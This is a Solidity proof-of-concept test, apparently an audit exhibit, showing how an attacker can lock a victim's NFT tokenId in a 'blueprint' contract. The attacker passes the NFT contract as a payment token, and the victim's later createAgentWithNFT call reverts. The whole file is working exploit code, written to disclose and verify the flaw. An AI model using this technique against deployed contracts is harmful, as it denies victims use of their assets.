// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L10_r1 is ExhibitHarness {
    MockERC721 nft;
    address attacker = address(0xB0B);
    address victim = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Admin setup: configure NFT contract and add it as a zero-cost payment address
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(nft));
        blueprint.setCreateAgentTokenCost(address(nft), 0);

        // Attacker calls createAgentWithToken with tokenAddress = NFT contract
        bytes32 projectId1 = keccak256("attackerProject");
        vm.prank(attacker);
        blueprint.createAgentWithToken(projectId1, "proposal", address(0), "server", address(nft));

        // Victim owns NFT tokenId 0
        nft.mint(victim, 0);

        // Victim attempts to create agent with NFT tokenId 0
        bytes32 projectId2 = keccak256("victimProject");
        vm.prank(victim);
        bool reverted = false;
        try blueprint.createAgentWithNFT(projectId2, "proposal", address(0), "server", 0) {
            // success
        } catch {
            reverted = true;
        }
        // Assert that victim's call reverts (i.e., tokenId locked)
        assertTrue(reverted, "tokenId not locked");
    }
}
